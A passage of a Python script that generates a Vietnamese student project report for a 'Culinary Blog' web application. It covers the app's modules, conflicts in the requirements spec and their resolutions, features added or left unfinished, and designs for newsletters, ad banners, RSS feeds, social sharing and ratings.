             "– Cách hoạt động: Không chỉ kiểm tra đuôi file hay header Content-Type do trình duyệt gửi lên (vốn rất dễ bị kẻ tấn công giả mạo từ file .exe/.php đổi tên thành .jpg), hàm ValidateMagicBytes(bytes, contentType) đọc trực tiếp các byte đầu tiên của luồng nhị phân: kiểm tra JPEG phải bắt đầu bằng 0xFF 0xD8 0xFF, PNG phải khớp 8 byte 89 50 4E 47 0D 0A 1A 0A, WebP phải có header RIFF...WEBP. Nếu hợp lệ mới đẩy lên bucket MinIO; nếu dịch vụ MinIO tạm thời ngắt kết nối, khối catch sẽ tự động chuyển hướng lưu xuống thư mục wwwroot/uploads (SaveToLocalStorageAsync) để hệ thống không bao giờ bị gián đoạn.")
        ],
        [
            "[Tham chiếu: Các file mã nguồn tương ứng của 4 thành viên đã trích dẫn chi tiết ở từng đoạn mã trên]"
        ]
    )

    # PHẦN II - CÂU 3A
    add_question_block(
        doc,
        "Câu 3a (Phần II): Ứng dụng có bao nhiêu module/tính năng?",
        [
            ("Tổng quan quy mô ứng dụng thực tế: ",
             "Hệ thống Culinary Blog được chia thành 8 Phân hệ (Modules) nghiệp vụ lớn với hơn 40 API Endpoints ở Backend và 17 trang giao diện (Pages) ở Frontend, cụ thể:"),
            ("1. Module Xác thực & Bảo mật Danh tính (Auth & Identity Security): ",
             "Đăng ký tài khoản, Đăng nhập Email/Mật khẩu, Đăng nhập nhanh Demo 1-Click, Đăng nhập Google OAuth 2.0, Xoay vòng Refresh Token (Token Rotation), Phát hiện đánh cắp token (Token Theft Detection), Đăng xuất thu hồi token, Quên mật khẩu, Đặt lại mật khẩu và Đổi mật khẩu có thước đo độ mạnh (Password Strength Meter)."),
            ("2. Module Quản lý Công thức & Vòng đời Bài viết (Recipe Management & Lifecycle): ",
             "Tạo công thức mới qua Wizard 4 bước (/recipes/new), Chỉnh sửa công thức có kiểm soát xung đột phiên làm việc Optimistic Concurrency RowVersion (/recipes/[id]/edit), Chuyển đổi trạng thái (Draft -> Published -> Archived), Xóa mềm (Soft Delete), Quản lý danh sách nguyên liệu (CRUD Ingredients) và Quản lý các bước thực hiện (CRUD Steps)."),
            ("3. Module Tìm kiếm Toàn văn & Khám phá Ẩm thực (Full-Text Search & Discovery): ",
             "Tìm kiếm tiếng Việt có dấu và không dấu bằng PostgreSQL unaccent + GIN Index, Bộ lọc kết hợp đa tiêu chí (theo 12 chuyên mục, độ khó, thời gian nấu), Sắp xếp động và Phân trang trên kho 55 công thức thực tế."),
            ("4. Module Trải nghiệm Nấu ăn Thông minh & Dinh dưỡng (Cooking Focus Mode & Nutrition): ",
             "Hiển thị 6 chỉ số dinh dưỡng (Calories, Protein, Carbs, Fat, Fiber, Sodium), Bộ quy đổi định lượng nguyên liệu tự động theo số người ăn (Servings Calculator), Hộp xem nhanh (Quick View Modal), Lightbox phóng to ảnh và Chế độ Nấu ăn Toàn màn hình (Cooking Focus Mode) tích hợp đồng hồ đếm ngược (Timer) cho từng bước."),
            ("5. Module Lưu trữ Đa phương tiện Đám mây (Media & Object Storage - MinIO S3): ",
             "Tải lên nhiều ảnh công thức và ảnh bìa danh mục, kiểm tra dung lượng <= 5MB, xác thực MIME type & Magic Bytes, băm SHA-256 checksum, chọn ảnh bìa chính (Set Primary Image), xóa ảnh và tự động fallback về Local Storage."),
            ("6. Module Quản trị Danh mục Ẩm thực (Category Management - Admin & Public): ",
             "Hiển thị 12 chuyên mục kèm thống kê số lượng món ăn có Redis Distributed Caching; trang Quản trị Danh mục cho Admin (/dashboard/categories) hỗ trợ Thêm/Sửa/Xóa danh mục, tự sinh Slug tiếng Việt và chặn xóa danh mục đang có công thức liên kết."),
            ("7. Module Quản trị Người dùng & Cộng đồng Tác giả (User Admin & Authors Directory): ",
             "Trang Hồ sơ cá nhân (/profile & /dashboard), Trang Vinh danh Đầu bếp & Tác giả công khai (/authors), và Trang Quản trị Người dùng cho Admin (/dashboard/users) hỗ trợ tìm kiếm, lọc theo Role/Status, phân quyền RBAC và khóa/mở khóa tài khoản."),
            ("8. Module Nhật ký Kiểm toán, Giám sát & Kiểm thử (Audit Logging, Health Checks & Testing): ",
             "Tự động ghi Audit Log Diff JSONB cho mọi thao tác thêm/sửa/xóa, Trang tra cứu Audit Logs cho Admin (/dashboard/logs), 3 endpoints Health Checks (/health, /health/live, /health/ready), Rate Limiting, Security Headers và bộ 71 bài kiểm thử tự động.")
        ],
        [
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.API/Endpoints/ – Toàn bộ 9 file định nghĩa Endpoints của hệ thống]",
            "[Tham chiếu: culinary-blog/src/frontend/src/app/ – Toàn bộ 17 file page.tsx thuộc 4 Route Groups]"
        ]
    )

    # PHẦN II - CÂU 3B & 3C
    add_question_block(
        doc,
        "Câu 3b & 3c (Phần II):\n- b. Nhóm bạn đã phát hiện những điểm mâu thuẫn nào trong file SRS do giáo viên cung cấp?\n- c. Hướng giải quyết các mâu thuẫn đó là gì? Tại sao bạn chọn phương án đó?",
        [
            ("Mâu thuẫn 1 – Giữa Hệ quản trị CSDL trong Slide bài giảng (SQL Server) và Đặc tả SRS (PostgreSQL 16): ",
             "– Điểm mâu thuẫn: Một số tài liệu bài giảng lý thuyết sử dụng cú pháp của SQL Server (như kiểu cột rowversion 8-byte nhị phân và Testcontainers.MsSql), trong khi tài liệu SRS v1.0.0 và yêu cầu Full-Text Search tiếng Việt lại yêu cầu dùng PostgreSQL 16 (sử dụng extension unaccent, kiểu tsvector, chỉ mục GIN và kiểu cột jsonb cho AuditLogs).\n"
             "– Hướng giải quyết & Lý do: Nhóm thống nhất chọn PostgreSQL 16 (Npgsql.EntityFrameworkCore.PostgreSQL) làm CSDL chính thức trong docker-compose.yml và CulinaryBlogDbContext.cs. Lý do là vì chỉ có PostgreSQL mới hỗ trợ trực tiếp hàm unaccent() kết hợp to_tsvector('simple', ...) và GIN Index cho tìm kiếm tiếng Việt không dấu tốc độ cao cũng như kiểu dữ liệu jsonb tối ưu cho Audit Log Diff."),
            ("Mâu thuẫn 2 – Đường dẫn API Nhật ký kiểm toán (/api/v1/audit-logs trong đặc tả Backend vs /api/v1/logs ở đặc tả Frontend): ",
             "– Điểm mâu thuẫn: Trong phần đặc tả API Backend của SRS gọi endpoint nhật ký là GET /api/v1/audit-logs, nhưng trong phần mô tả trang quản trị Frontend (/dashboard/logs) lại tham chiếu tới đường dẫn rút gọn /api/v1/logs.\n"
             "– Hướng giải quyết & Lý do: Trong file AuditLogEndpoints.cs (dòng 24–33 và 120–136), nhóm đã đăng ký ĐỒNG THỜI cả hai route group (/api/v1/audit-logs và alias /api/v1/logs) cùng trỏ về một hàm xử lý handler duy nhất. Cách giải quyết này giúp hệ thống tương thích tuyệt đối với cả tài liệu đặc tả lẫn mọi kịch bản chấm điểm tự động mà không bị lỗi 404."),
            ("Mâu thuẫn 3 – Tên tham số tìm kiếm từ khóa trên Query String (q vs keyword vs searchTerm): ",
             "– Điểm mâu thuẫn: Ở các phần khác nhau của tài liệu đặc tả, tham số tìm kiếm lúc được ghi là ?q=..., lúc là ?keyword=..., lúc lại là ?searchTerm=...\n"
             "– Hướng giải quyết & Lý do: Tại các Endpoints (như UserEndpoints.cs dòng 72–80, RecipeEndpoints.cs dòng 34 và 283), nhóm hỗ trợ nhận linh hoạt các tham số này (ví dụ var effectiveSearch = !string.IsNullOrWhiteSpace(searchTerm) ? searchTerm : q;). Nhờ vậy dù Client hay bộ test truyền ?q= hay ?searchTerm= thì API đều lọc dữ liệu chính xác."),
            ("Mâu thuẫn 4 – Quy tắc xuất bản công thức (Tạo phát ăn ngay vs Bắt buộc tạo Draft trước rồi mới thêm Ingredients/Steps và Publish): ",
             "– Điểm mâu thuẫn: Trong Domain Rule của SRS quy định một Recipe mới tạo bằng POST /api/v1/recipes luôn khởi đầu ở trạng thái Draft, và phương thức recipe.Publish() sẽ ném ngoại lệ DomainException nếu chưa có ít nhất 1 Ingredient và 1 Step (rule RECIPE_PUBLISH_INCOMPLETE). Trong khi đó ở giao diện người dùng, tác giả lại muốn điền toàn bộ thông tin trên 1 form rồi bấm 'Xuất bản ngay'.\n"
             "– Hướng giải quyết & Lý do: Nhóm thiết kế giao diện CreateRecipeWizard.tsx gồm 4 bước trên cùng một màn hình; khi người dùng bấm 'Xuất bản ngay', hàm recipeManagementService.submitFullRecipe() sẽ tự động điều phối chuỗi gọi API ngầm theo đúng thứ tự chuẩn của Domain: POST /recipes (tạo Draft) -> POST /ingredients -> POST /steps -> POST /images -> cuối cùng mới gọi POST /recipes/{id}/publish. Giải pháp này vừa giữ nguyên sự chặt chẽ của Domain Aggregate Root ở Backend, vừa mang lại trải nghiệm 1-click mượt mà cho người dùng ở Frontend.")
        ],
        [
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.API/Endpoints/AuditLogEndpoints.cs – Map đồng thời /api/v1/audit-logs và /api/v1/logs (dòng 24–33)]",
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.API/Endpoints/UserEndpoints.cs – Hỗ trợ đồng thời tham số searchTerm và q (dòng 71–81)]",
            "[Tham chiếu: culinary-blog/src/frontend/src/services/recipeManagementService.ts – Hàm submitFullRecipe() điều phối tuần tự 5 bước gọi API tuân thủ Domain Rule]"
        ]
    )

    # PHẦN II - CÂU 3D
    add_question_block(
        doc,
        "Câu 3d (Phần II): Những điểm/tính năng mới (so với đặc tả trong file SRS) trong ứng dụng mà bạn đã xây dựng.",
        [
            ("1. Chế độ Nấu ăn Toàn màn hình rảnh tay (Cooking Focus Mode) kèm Đồng hồ đếm ngược (Timer) từng bước: ",
             "Khi người dùng đang ở trong bếp tay ướt hoặc dính bột, họ có thể bấm nút 'Bắt đầu nấu (Focus Mode)' trên trang chi tiết món ăn để mở giao diện toàn màn hình chữ lớn (CookingModeModal.tsx), hỗ trợ điều hướng bước nấu bằng phím mũi tên bàn phím (ArrowLeft/ArrowRight), tích hợp đồng hồ đếm ngược (Countdown Timer) tự động lấy số phút của từng bước nấu và đánh dấu hoàn thành từng công đoạn."),
            ("2. Bộ quy đổi định lượng nguyên liệu tự động theo khẩu phần ăn (Interactive Servings Calculator): ",
             "Trên trang chi tiết công thức (RecipeIngredients.tsx), người dùng có thể bấm nút (+/-) để tăng hoặc giảm số người ăn (ví dụ từ 4 người lên 6 người); toàn bộ khối lượng nguyên liệu sẽ tự động nhân hệ số tỷ lệ và làm tròn thông minh theo thời gian thực kèm checklist đi chợ."),
            ("3. Tiện ích Đăng nhập nhanh Demo 1-Click đa vai trò trên màn hình /login: ",
             "Để hỗ trợ giảng viên và hội đồng chấm điểm kiểm tra nhanh phân quyền mà không tốn thời gian gõ lại email/password nhiều lần, nhóm tích hợp khu vực 'DEMO 1-CLICK' trên trang /login cho phép chuyển đổi tức thì giữa tài khoản Quản trị viên (Admin) và Đầu bếp (Author)."),
            ("4. Cơ chế Kiểm tra chữ ký tệp tin nhị phân (Magic Bytes Validation) & Local Storage Fallback cho MinIO: ",
             "Khi tải ảnh lên, ngoài việc kiểm tra đuôi file và kích thước 5MB, MinioStorageService.cs còn đọc trực tiếp các byte đầu tiên của file (Magic Bytes) để chống giả mạo file thực thi độc hại, tính mã băm SHA-256 Checksum, đồng thời tự động chuyển sang lưu vào thư mục cục bộ (wwwroot/uploads) nếu container MinIO gặp sự cố."),
            ("5. Cơ chế Phát hiện đánh cắp phiên (Token Theft Detection) & Tự động thu hồi toàn bộ chuỗi Refresh Token: ",
             "Khi phát hiện một Refresh Token đã qua sử dụng bị gửi lại lần thứ 2, hoặc khi Admin bấm khóa một tài khoản vi phạm tại /dashboard/users, hệ thống tự động quét và thu hồi (IsRevoked = true) toàn bộ các phiên đăng nhập đang hoạt động của tài khoản đó."),
            ("6. Tài liệu API tương tác thế hệ mới Scalar UI chuẩn OpenAPI 3.1 (/scalar/v1): ",
             "Thay vì giao diện Swagger cũ, nhóm tích hợp Scalar.AspNetCore giao diện hiện đại kèm BearerSecuritySchemeTransformer hỗ trợ thử nghiệm trực tiếp toàn bộ 40+ endpoints ngay trên trình duyệt.")
        ],
        [
            "[Tham chiếu: culinary-blog/src/frontend/src/components/recipe-detail/CookingModeModal.tsx & RecipeIngredients.tsx]",
            "[Tham chiếu: culinary-blog/src/frontend/src/app/(auth)/login/page.tsx – Tính năng handleQuickLogin (Demo 1-Click)]",
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.Infrastructure/Storage/MinioStorageService.cs – ValidateMagicBytes & SaveToLocalStorageAsync]"
        ]
    )

    # PHẦN II - CÂU 3E
    add_question_block(
        doc,
        "Câu 3e (Phần II): Những tính năng mà bạn chưa cài đặt, những việc mà bạn chưa làm theo phân công. Giải thích lý do.",
        [
            ("Tinh thần báo cáo trung thực dựa trên mã nguồn thực tế: ",
             "Về mặt bảng phân công nhiệm vụ của 8 bài Lab (từ Lab 01 đến Lab 08), cả 4 thành viên trong nhóm đều đã hoàn thành 100% các mã công việc được giao và vượt qua toàn bộ 71/71 bài kiểm thử tự động. Tuy nhiên, khi rà soát sâu vào mã nguồn để đối chiếu giữa tầng Giao diện (Frontend) và tầng Cơ sở dữ liệu (Backend), có 3 hạng mục mở rộng đang dừng ở mức mô phỏng phía Client hoặc mới dựng sẵn bảng DB mà chưa nối API hoàn chỉnh:"),
            ("1. Tính năng Bình luận (Comments) và Đánh giá sao (Ratings) chưa lưu xuống bảng CSDL PostgreSQL: ",
             "– Thực trạng trong code: Trên giao diện trang chi tiết công thức (/recipes/[id]), nhóm đã xây dựng hoàn chỉnh component CommentSection.tsx cho phép chọn từ 1–5 sao, nhập bình luận, tính điểm trung bình và thả tim. Tuy nhiên, dữ liệu bình luận hiện đang được xử lý bởi src/services/commentService.ts (lưu trong bộ nhớ phía Client) chứ chưa có bảng RecipeComments và API endpoint tương ứng ở Backend.\n"
             "– Lý do: Trong lộ trình 8 bài Lab, trọng tâm Backend ưu tiên hoàn thiện sâu vòng đời của Aggregate Root Recipe (Steps, Ingredients, Images, Nutrition), Bảo mật JWT/BOLA, MinIO S3, User/Category Admin và AuditLogInterceptor."),
            ("2. Các bảng RecipeFavorites (Yêu thích) và RecipeCollections (Bộ sưu tập) đã có trong DbContext nhưng chưa mở API Endpoints: ",
             "– Thực trạng trong code: Trong CulinaryBlogDbContext.cs (dòng 21–23 và 486–585), nhóm đã thiết kế đầy đủ các Domain Entities và cấu hình bảng RecipeFavorites, RecipeCollections, RecipeCollectionItems. Trên giao diện RecipeCard.tsx và RecipeHero.tsx cũng đã có nút bấm Lưu công thức (Bookmark), nhưng nút này hiện mới đổi trạng thái state cục bộ trên UI chứ chưa gọi xuống API Backend.\n"
             "– Lý do: Nhóm dành thời gian ưu tiên cho việc hoàn thiện kiểm thử tích hợp (47 Integration Tests) và chuẩn bị bộ dữ liệu thật gồm 12 Category và 55 Công thức món ăn chi tiết theo yêu cầu nghiệm thu cuối kỳ."),
            ("3. Gửi Email thực tế qua SMTP/SendGrid cho tính năng Quên mật khẩu: ",
             "– Thực trạng trong code: Khi gọi POST /api/v1/auth/forgot-password, Backend đã sinh mã token khôi phục chuẩn mật mã HMAC-SHA256 và áp dụng cơ chế chống dò quét tài khoản (Anti-User Enumeration), nhưng hiện trả token qua môi trường phát triển/log để chuyển sang màn hình /reset-password chứ chưa đấu nối dịch vụ gửi mail trả phí bên thứ ba (như SendGrid/AWS SES).\n"
             "– Lý do: Giúp việc chạy kiểm thử tự động (AuthPasswordTests.cs) và demo trực tiếp trên máy локаl không bị phụ thuộc vào hạn mức hay cấu hình tài khoản SMTP bên ngoài.")
        ],
        [
            "[Tham chiếu: culinary-blog/src/frontend/src/components/comments/CommentSection.tsx & src/services/commentService.ts – Xử lý bình luận ở tầng Client]",
            "[Tham chiếu: culinary-blog/src/backend/src/CulinaryBlog.Infrastructure/Persistence/CulinaryBlogDbContext.cs – Các DbSet RecipeFavorites, RecipeCollections đã dựng sẵn ở tầng Database]"
        ]
    )


def build_part3_and_conclusion(doc):
    doc.add_page_break()
    add_section_heading(doc, "IV. PHẦN III – GIẢI QUYẾT VẤN ĐỀ & THIẾT KẾ TÍNH NĂNG MỚI (CÂU 1 – CÂU 9)")

    # PHẦN III - CÂU 1
    add_question_block(
        doc,
        "Câu 1 (Phần III): Để bổ sung tính năng cho người dùng đăng ký nhận thông báo qua email khi hệ thống Culinary Blog có xuất bản bài viết/công thức món ăn mới, bạn cần làm gì?",
        [
            ("Hiện trạng đã có trong mã nguồn dự án: ",
             "Ở Frontend, trong component HomeSidebar.tsx (dòng 298–336), nhóm đã thiết kế sẵn giao diện Widget 'Bản Tin Món Ngon – Nhận công thức nấu ăn mới nhất gửi thẳng tới hòm thư' với ô nhập email và trạng thái đăng ký. Ở Backend, trong tầng Application (Application/Common/Interfaces/IBackgroundJobQueue.cs), nhóm cũng đã định nghĩa sẵn interface hàng đợi xử lý ngầm IBackgroundJobQueue."),
            ("Giải pháp thiết kế & Các bước thực hiện mở rộng hoàn chỉnh: ",
             "– Bước 1 (Tầng Domain & Database): Tạo thực thể NewsletterSubscriber kế thừa BaseEntity gồm các trường: Email (Unique Index), IsVerified (bool), UnsubscribeToken (string - mã băm để người dùng hủy đăng ký 1-click), SubscribedAt (DateTime). Khai báo DbSet<NewsletterSubscriber> trong CulinaryBlogDbContext và chạy Migration.\n"
             "– Bước 2 (API Đăng ký & Hủy đăng ký): Tạo SubscribeNewsletterCommand (có FluentValidation kiểm tra định dạng email và chống trùng lặp) gắn vào endpoint POST /api/v1/newsletter/subscribe (có gắn Rate Limiting chống spam) và GET /api/v1/newsletter/unsubscribe?token=...\n"
             "– Bước 3 (Tích hợp Domain Event & Background Worker khi Xuất bản món ăn): Khi tác giả hoặc Admin gọi POST /api/v1/recipes/{id}/publish (trong PublishRecipeCommandHandler), sau khi recipe.Publish() và SaveChangesAsync() thành công, Handler tuyệt đối KHÔNG gửi email đồng bộ ngay trong HTTP request (vì nếu có 10.000 người đăng ký sẽ làm treo request của tác giả). Thay vào đó, Handler đẩy một tác vụ (Job/Event RecipePublishedNotificationJob) vào IBackgroundJobQueue (chạy bằng .NET BackgroundService / IHostedService kết hợp Channel<T> hoặc Hangfire).\n"
             "– Bước 4 (Dịch vụ gửi mail IEmailService): Worker chạy ngầm lấy danh sách người đăng ký đang hoạt động theo từng lô (Batch 100 email), dựng nội dung HTML từ thông tin món ăn mới (Title, CoverImageUrl, Description, Link /recipes/{slug}) và gửi qua SMTP / SendGrid API."),
            ("Lý do lựa chọn & Phân tích Ưu – Nhược điểm: ",
             "– Lý do chọn xử lý bất đồng bộ qua BackgroundService / Queue: Tách biệt luồng xuất bản bài viết của đầu bếp khỏi luồng gửi mail mạng bên ngoài.\n"
             "– Ưu điểm: API PublishRecipe vẫn phản hồi cực nhanh (< 50ms); nếu dịch vụ SMTP tạm thời lỗi, Background Worker có thể tự động thử lại (Retry với Exponential Backoff) mà không làm hỏng giao tác xuất bản món ăn.\n"
             "– Nhược điểm: Nếu chỉ dùng In-Memory Queue (Channel<T>), các job đang chờ trong RAM có thể mất nếu server đột ngột tắt nguồn (khắc phục bằng cách lưu trạng thái hàng đợi vào Redis hoặc bảng OutboxMessages trong PostgreSQL).")
        ],
        [
            "[Tham chiếu hiện có: culinary-blog/src/frontend/src/components/home/HomeSidebar.tsx – Widget Đăng ký Bản Tin Món Ngon (dòng 298–336)]",
            "[Tham chiếu hiện có: culinary-blog/src/backend/src/CulinaryBlog.Application/Common/Interfaces/IBackgroundJobQueue.cs & Features/Recipes/Handlers/PublishRecipeCommandHandler.cs]"
        ]
    )

    # PHẦN III - CÂU 2
    add_question_block(
        doc,
        "Câu 2 (Phần III): Giả sử, hệ thống Culinary Blog có lượt truy cập hàng ngày lớn. Chủ kênh muốn thêm chức năng đặt banner quảng cáo có thu phí. Hãy trình bày giải pháp để bổ sung tính năng này.",
        [
            ("Giải pháp thiết kế kiến trúc chịu tải cao cho hệ thống Banner Quảng cáo có thu phí: ",
             "Vì hệ thống có lượt truy cập hàng ngày rất lớn, yêu cầu sống còn của tính năng Banner Quảng cáo là: (1) Việc hiển thị banner không được làm chậm tốc độ tải trang công thức, và (2) Việc đếm lượt hiển thị (Impressions) / lượt nhấp chuột (Clicks) để tính phí cho nhà quảng cáo không được ghi trực tiếp từng dòng vào PostgreSQL trên mỗi lượt xem vì sẽ làm nghẽn (bottleneck) Database."),
            ("Các bước cài đặt chi tiết: ",
             "– Bước 1 (Thiết kế CSDL trong PostgreSQL): Tạo bảng AdCampaigns / AdBanners gồm: Id, Title, AdvertiserName, ImageUrl (lưu trên MinIO S3), TargetUrl (link đích), PlacementPosition (enum: HomeHeroTop, SidebarRight, RecipeDetailInline, FooterBanner), StartDate, EndDate,PricingModel (CPC - tính phí theo click hoặc CPM - tính phí theo 1000 lượt hiển thị), BudgetLimit, CurrentViews, CurrentClicks, IsActive.\n"
             "– Bước 2 (Tối ưu Đọc danh sách Banner bằng Redis Distributed Cache): Tạo query GetActiveBannersQuery(PlacementPosition) implement ICacheableQuery (tận dụng ngay QueryCacheBehavior và RedisCacheService có sẵn của dự án với TTL 5–10 phút). Nhờ đó 99.9% lượt truy cập trang chủ và trang công thức sẽ lấy danh sách banner trực tiếp từ RAM của Redis mà không chạm vào PostgreSQL.\n"
             "– Bước 3 (Ghi nhận lượt xem & lượt click qua Redis Atomic Counter + Background Flush): Khi người dùng xem hoặc click vào banner (POST /api/v1/ads/{id}/track-click), API chỉ thực hiện lệnh tăng bộ đếm nguyên tử cực nhanh trong Redis (HINCRBY ad:stats:{id} clicks 1) và kiểm tra chống gian lận click (Rate Limiting / IP + UserAgent deduplication). Định kỳ mỗi 1–5 phút, một BackgroundService sẽ gom tổng số lượt xem/click từ Redis cập nhật hàng loạt (Batch Update) xuống bảng PostgreSQL và tự động tắt (IsActive = false) các chiến dịch đã hết ngân sách hoặc hết hạn.\n"
             "– Bước 4 (Giao diện Frontend & Admin): Trên Frontend tạo component <AdBannerSlot position=\"SidebarRight\" /> sử dụng Next.js <Image> với khung kích thước cố định (aspect-ratio) để không gây giật bố cục (CLS = 0). Xây dựng thêm trang Quản trị Quảng cáo (/dashboard/ads) cho Admin duyệt banner, tải ảnh lên MinIO và xem báo cáo doanh thu/CTR."),
            ("Ưu điểm & Nhược điểm của giải pháp: ",
             "– Ưu điểm: Chịu tải hàng trăm ngàn lượt xem/giây nhờ đọc từ Redis Cache và đếm click trên Redis; tích hợp mượt mà với hạ tầng MinIO S3 và Redis sẵn có của Culinary Blog.\n"
             "– Nhược điểm: Số liệu thống kê trong bảng PostgreSQL có độ trễ vài phút (Eventual Consistency) so với bộ đếm thời gian thực trên Redis.")
        ],
        [
            "[Tham chiếu hạ tầng tái sử dụng: culinary-blog/src/backend/src/CulinaryBlog.Infrastructure/Caching/RedisCacheService.cs & Storage/MinioStorageService.cs]"
        ]
    )

    # PHẦN III - CÂU 3
    add_question_block(
        doc,
        "Câu 3 (Phần III): Chủ kênh Culinary Blog muốn cung cấp tính năng RSS feed, bạn hãy trình bày cách làm.",
        [
            ("Bản chất của RSS Feed: ",
             "RSS (Really Simple Syndication) là một tài liệu chuẩn định dạng XML (RSS 2.0) với Content-Type là application/rss+xml, liệt kê các bài viết/công thức mới xuất bản (gồm <title>, <link>, <description>, <pubDate>, <guid>, <category>, <enclosure> cho ảnh bìa) để các trình đọc tin (Feedly, RSS Reader) hoặc các hệ thống đối tác tự động cập nhật."),
            ("2 Phương án triển khai thực tế trong dự án Culinary Blog (kết hợp cả hai hoặc chọn Route Handler trên Next.js 16): ",
             "– Cách 1 (Triển khai Route Handler chuẩn trên Next.js 16 App Router – Khuyên dùng): "
             "Tạo file src/app/rss.xml/route.ts (hoặc src/app/feed.xml/route.ts) xuất hàm async function GET(). Bên trong hàm này, lấy danh sách 20–50 công thức mới nhất có Status == 'Published' (sắp xếp theo PublishedAt giảm dần), dựng chuỗi XML chuẩn RSS 2.0 (chú ý bọc nội dung mô tả trong <![CDATA[...]]> hoặc escape ký tự đặc biệt XML), và trả về new Response(xmlContent, { headers: { 'Content-Type': 'application/rss+xml; charset=utf-8', 'Cache-Control': 'public, s-maxage=3600, stale-while-revalidate=86400' } }).\n"
             "– Cách 2 (Triển khai Endpoint trên Backend .NET 10 Minimal API): "
             "Tạo endpoint GET /api/v1/recipes/rss trong RecipeEndpoints.cs sử dụng lớp chuẩn System.ServiceModel.Syndication.SyndicationFeed của .NET kết hợp XmlWriter để xuất luồng XML trực tiếp từ truy vấn _unitOfWork.Recipes.GetPagedAsync(page: 1, pageSize: 30, status: RecipeStatus.Published), đồng thời lưu cache chuỗi XML trong Redis 15 phút.\n"
             "– Bước cuối (Tích hợp Auto-discovery trên HTML Head): Trong file src/app/layout.tsx của Next.js, bổ sung thuộc tính alternates: { types: { 'application/rss+xml': 'https://culinaryblog.vn/rss.xml' } } vào đối tượng metadata để trình duyệt và công cụ tìm kiếm tự động nhận diện nguồn RSS của blog."),
            ("Ưu điểm & Nhược điểm: ",
             "– Ưu điểm: Cài đặt cực kỳ nhanh gọn, không cần thay đổi cấu trúc Database, tăng mạnh khả năng SEO và tự động hóa việc phân phối công thức mới tới độc giả trung thành.\n"
             "– Nhược điểm: Nếu không đặt Cache-Control hoặc Redis Cache, các bot đọc RSS quét liên tục có thể tạo nhiều truy vấn lặp lại vào DB.")
        ],
        [
            "[Tham chiếu vị trí tích hợp: culinary-blog/src/frontend/src/app/layout.tsx (khai báo metadata alternates) & culinary-blog/src/backend/src/CulinaryBlog.API/Endpoints/RecipeEndpoints.cs]"
        ]
    )

    # PHẦN III - CÂU 4
    add_question_block(
        doc,
        "Câu 4 (Phần III): Làm thế nào để bổ sung tính năng chia sẻ bài viết ở trang Culinary Blog lên mạng xã hội (Facebook, Twitter, …)?",
        [
            ("Hiện trạng đã có trong mã nguồn dự án: ",
             "Trong component RecipeHero.tsx (dòng 92–98 và 221–224), nhóm đã cài đặt nút 'Chia sẻ' với hàm handleShare() sao chép đường dẫn bài viết vào khay nhớ tạm (navigator.clipboard.writeText(window.location.href)). Để nâng cấp thành tính năng chia sẻ trực tiếp lên Facebook, Twitter (X), Zalo, Telegram kèm hiển thị thẻ xem trước (Rich Social Preview Card có ảnh món ăn, tiêu đề, mô tả), cần thực hiện 2 phần:"),
            ("Bước 1 – Cấu hình Dynamic Open Graph (OG) & Twitter Card Metadata phía Server Next.js 16 (Quan trọng nhất): ",
             "Khi người dùng dán link lên Facebook hoặc Twitter, bot của mạng xã hội (như facebookexternalhit) không chạy JavaScript phía Client mà chỉ đọc các thẻ <meta property=\"og:...\"> trong HTML trả về từ Server. "
             "Do đó, tại route chi tiết công thức (src/app/(main)/recipes/[id]/page.tsx hoặc layout.tsx), ta xuất hàm generateMetadata({ params }): gọi API lấy thông tin công thức theo id/slug và trả về đối tượng Metadata của Next.js gồm:\n"
             "+ openGraph: { title: recipe.title, description: recipe.description, url: `https://culinaryblog.vn/recipes/${recipe.slug}`, type: 'article', images: [{ url: recipe.coverImageUrl, width: 1200, height: 630, alt: recipe.title }] }\n"
             "+ twitter: { card: 'summary_large_image', title: recipe.title, description: recipe.description, images: [recipe.coverImageUrl] }."),
            ("Bước 2 – Bổ sung Menu Chia sẻ Mạng xã hội (Social Share Intents & Web Share API) trên RecipeHero.tsx: ",
             "Nâng cấp nút 'Chia sẻ' trong RecipeHero.tsx thành một Popover/Dropdown gồm các tùy chọn:\n"
             "– Chia sẻ lên Facebook: Mở cửa sổ popup tới https://www.facebook.com/sharer/sharer.php?u=${encodeURIComponent(currentUrl)}\n"
             "– Chia sẻ lên Twitter (X): Mở https://twitter.com/intent/tweet?url=${encodeURIComponent(currentUrl)}&text=${encodeURIComponent(recipe.title)}\n"
             "– Chia sẻ qua Web Share API gốc trên điện thoại di động: Kiểm tra nếu trình duyệt hỗ trợ navigator.share({ title: recipe.title, text: recipe.description, url: currentUrl }) thì mở bảng chia sẻ hệ thống (Zalo, Messenger, AirDrop) chỉ với 1 chạm, đồng thời giữ lại nút Copy Link."),
            ("Ưu điểm & Nhược điểm: ",
             "– Ưu điểm: Sử dụng Share Intent URL kết hợp Next.js generateMetadata không cần nhúng SDK JavaScript nặng nề của Facebook/Twitter, không làm giảm điểm hiệu năng trang và bảo vệ quyền riêng tư người dùng.\n"
             "– Nhược điểm: Để bot của Facebook/Twitter cào được ảnh Open Graph, ứng dụng cần được triển khai lên tên miền công khai (Public URL) thay vì localhost.")
        ],
        [
            "[Tham chiếu hiện có: culinary-blog/src/frontend/src/components/recipe-detail/RecipeHero.tsx – Hàm handleShare() và nút Chia sẻ (dòng 92–98, 221–224)]",
            "[Tham chiếu vị trí mở rộng: culinary-blog/src/frontend/src/app/(main)/recipes/[id]/page.tsx]"
        ]
    )

    # PHẦN III - CÂU 5
    add_question_block(
        doc,
        "Câu 5 (Phần III): Hãy trình bày các bước cần thực hiện để cho phép người dùng đánh giá (1-5 sao) công thức món ăn.",
        [
            ("Hiện trạng đã có trong mã nguồn dự án: ",
             "Trên Frontend, tại component CommentSection.tsx (dòng 104–133), nhóm đã xây dựng giao diện chọn từ 1 đến 5 sao có hiệu ứng hover và tính điểm trung bình hiển thị trên RecipeCard.tsx và RecipeHero.tsx (trường averageRating và reviewCount trong RecipeSummaryDto). Để nâng cấp thành tính năng lưu trữ bền vững dưới CSDL PostgreSQL và chống spam đánh giá, cần thực hiện 5 bước theo chuẩn Clean Architecture của dự án:"),
            ("Các bước thiết kế và cài đặt từ Database đến Frontend: ",
